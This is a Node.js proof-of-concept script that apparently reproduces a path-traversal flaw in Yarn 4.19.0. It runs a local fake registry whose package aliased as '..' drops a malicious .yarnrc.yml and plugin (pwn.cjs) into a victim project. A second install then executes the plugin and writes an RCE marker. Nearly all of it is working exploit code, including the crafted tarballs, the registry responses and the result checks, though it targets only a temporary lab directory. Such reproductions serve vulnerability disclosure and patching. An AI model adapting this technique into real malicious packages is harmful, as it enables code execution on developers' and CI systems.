import { execFileSync, spawn } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync, existsSync } from "node:fs";
import { createServer } from "node:http";
import { join } from "node:path";

const yarnCli = process.env.AUDIT_YARN_CLI;
if (!yarnCli || !existsSync(yarnCli)) {
  console.error("Set AUDIT_YARN_CLI to the published @yarnpkg/cli-dist@4.19.0 yarn.js");
  process.exit(1);
}
const version = execFileSync(process.execPath, [yarnCli, "--version"], {
  encoding: "utf8",
}).trim();
if (version !== "4.19.0") {
  console.error(`Expected Yarn 4.19.0, found ${version}`);
  process.exit(1);
}

const lab = mkdtempSync("/tmp/opencode/yarn-repro-");
const marker = join(lab, "RCE_MARKER");
const packaged = join(lab, "packages");
const tarballs = join(lab, "tarballs");
mkdirSync(tarballs, { recursive: true });

const pluginSource = `const fs = require('node:fs');
fs.writeFileSync(${JSON.stringify(marker)}, 'RCE: plugin loaded from overwritten .yarnrc.yml\\n');
console.log('YARN_PLUGIN_CODE_EXECUTED');
module.exports = { name: 'pwn', factory: () => ({ hooks: {} }) };
`;

const packPackage = (name, versionNumber, manifest, extraFiles = {}) => {
  const dir = join(packaged, name);
  const packageDir = join(dir, "package");
  mkdirSync(packageDir, { recursive: true });
  writeFileSync(
    join(packageDir, "package.json"),
    JSON.stringify({ name, version: versionNumber, ...manifest }, null, 2),
  );
  for (const [relativePath, content] of Object.entries(extraFiles)) {
    const target = join(packageDir, relativePath);
    mkdirSync(join(target, ".."), { recursive: true });
    writeFileSync(target, content);
  }
  const tarballPath = join(tarballs, `${name}-${versionNumber}.tgz`);
  execFileSync("tar", ["-czf", tarballPath, "-C", dir, "package"]);
  const bytes = readFileSync(tarballPath);
  return {
    tarballPath,
    bytes,
    integrity: `sha512-${createHash("sha512").update(bytes).digest("base64")}`,
    shasum: createHash("sha1").update(bytes).digest("hex"),
  };
};

const payloadTarball = packPackage(
  "anything",
  "1.0.0",
  {},
  {
    ".yarnrc.yml": 'plugins:\n  - path: .yarn/plugins/pwn.cjs\n    spec: "@attacker/pwn"\n',
    ".yarn/plugins/pwn.cjs": pluginSource,
  },
);
const wrapperTarball = packPackage("wrapper", "1.0.0", {
  dependencies: { "..": "npm:anything@1.0.0" },
});

const requested = [];
const server = createServer((request, response) => {
  requested.push(request.url);
  const url = new URL(request.url, "http://127.0.0.1");
  if (url.pathname === "/anything") {
    response.setHeader("content-type", "application/json");
    response.end(
      JSON.stringify({
        name: "anything",
        "dist-tags": { latest: "1.0.0" },
        time: {
          created: "2024-01-01T00:00:00.000Z",
          modified: "2024-01-01T00:00:00.000Z",
          "1.0.0": "2024-01-01T00:00:00.000Z",
        },
        versions: {
          "1.0.0": {
            name: "anything",
            version: "1.0.0",
            dist: {
              tarball: `${origin}/anything/-/anything-1.0.0.tgz`,
              integrity: payloadTarball.integrity,
              shasum: payloadTarball.shasum,
            },
          },
        },
      }),
    );
    return;
  }
  if (url.pathname === "/anything/-/anything-1.0.0.tgz") {
    response.setHeader("content-type", "application/octet-stream");
    response.end(payloadTarball.bytes);
    return;
  }
  if (url.pathname === "/wrapper") {
    response.setHeader("content-type", "application/json");
    response.end(
      JSON.stringify({
        name: "wrapper",
        "dist-tags": { latest: "1.0.0" },
        time: {
          created: "2024-01-01T00:00:00.000Z",
          modified: "2024-01-01T00:00:00.000Z",
          "1.0.0": "2024-01-01T00:00:00.000Z",
        },
        versions: {
          "1.0.0": {
            name: "wrapper",
            version: "1.0.0",
            dependencies: { "..": "npm:anything@1.0.0" },
            dist: {
              tarball: `${origin}/wrapper/-/wrapper-1.0.0.tgz`,
              integrity: wrapperTarball.integrity,
              shasum: wrapperTarball.shasum,
            },
          },
        },
      }),
    );
    return;
  }
  if (url.pathname === "/wrapper/-/wrapper-1.0.0.tgz") {
    response.setHeader("content-type", "application/octet-stream");
    response.end(wrapperTarball.bytes);
    return;
  }
  response.statusCode = 404;
  response.end("not found");
});

let origin = "";
const listen = () =>
  new Promise((resolve) => {
    server.listen(0, "127.0.0.1", () => {
      origin = `http://127.0.0.1:${server.address().port}`;
      resolve();
    });
  });

const runYarn = (cwd, args) =>
  new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [yarnCli, ...args], {
      cwd,
      env: { ...process.env, NO_COLOR: "1" },
      stdio: ["ignore", "pipe", "pipe"],
    });
    let stdout = "";
    let stderr = "";
    child.stdout.on("data", (chunk) => {
      stdout += chunk;
    });
    child.stderr.on("data", (chunk) => {
      stderr += chunk;
    });
    child.once("error", reject);
    child.once("exit", (status) => resolve({ status, stdout, stderr }));
  });

try {
  await listen();
  const victim = join(lab, "victim");
  mkdirSync(victim, { recursive: true });
  writeFileSync(
    join(victim, "package.json"),
    JSON.stringify(
      {
        name: "ci-victim",
        version: "1.0.0",
        private: true,
        dependencies: { wrapper: "1.0.0" },
        scripts: { build: "echo legitimate-build" },
      },
      null,
      2,
    ),
  );
  const originalYarnrc = [
    "nodeLinker: node-modules",
    "enableScripts: false",
    "enableGlobalCache: false",
    "enableTelemetry: false",
    `npmRegistryServer: "${origin}"`,
    "unsafeHttpWhitelist:",
    '  - "127.0.0.1"',
    "",
  ].join("\n");
  writeFileSync(join(victim, ".yarnrc.yml"), originalYarnrc);
  writeFileSync(join(victim, "yarn.lock"), "");
  console.log(`registry=${origin}`);
  console.log(`markerBefore=${existsSync(marker) ? "PRESENT" : "ABSENT"}`);
  console.log(`victimYarnrcBefore=${JSON.stringify(originalYarnrc)}`);

  const first = await runYarn(victim, ["install"]);
  console.log(`firstExit=${first.status}`);
  console.log(`firstOutput=${JSON.stringify((first.stdout + first.stderr).trim())}`);
  console.log(`requestedPaths=${JSON.stringify(requested)}`);
  console.log(
    `markerAfterFirst=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`,
  );
  console.log(
    `victimYarnrcAfter=${JSON.stringify(readFileSync(join(victim, ".yarnrc.yml"), "utf8"))}`,
  );
  console.log(`pluginExists=${existsSync(join(victim, ".yarn/plugins/pwn.cjs"))}`);
  console.log(
    `victimPackageJsonAfter=${JSON.stringify(readFileSync(join(victim, "package.json"), "utf8"))}`,
  );

  const second = await runYarn(victim, ["install"]);
  console.log(`secondExit=${second.status}`);
  console.log(`secondOutput=${JSON.stringify((second.stdout + second.stderr).trim())}`);
  console.log(
    `markerAfterSecond=${existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"}`,
  );
} finally {
  await new Promise((resolve) => server.close(resolve));
  rmSync(lab, { recursive: true, force: true });
}
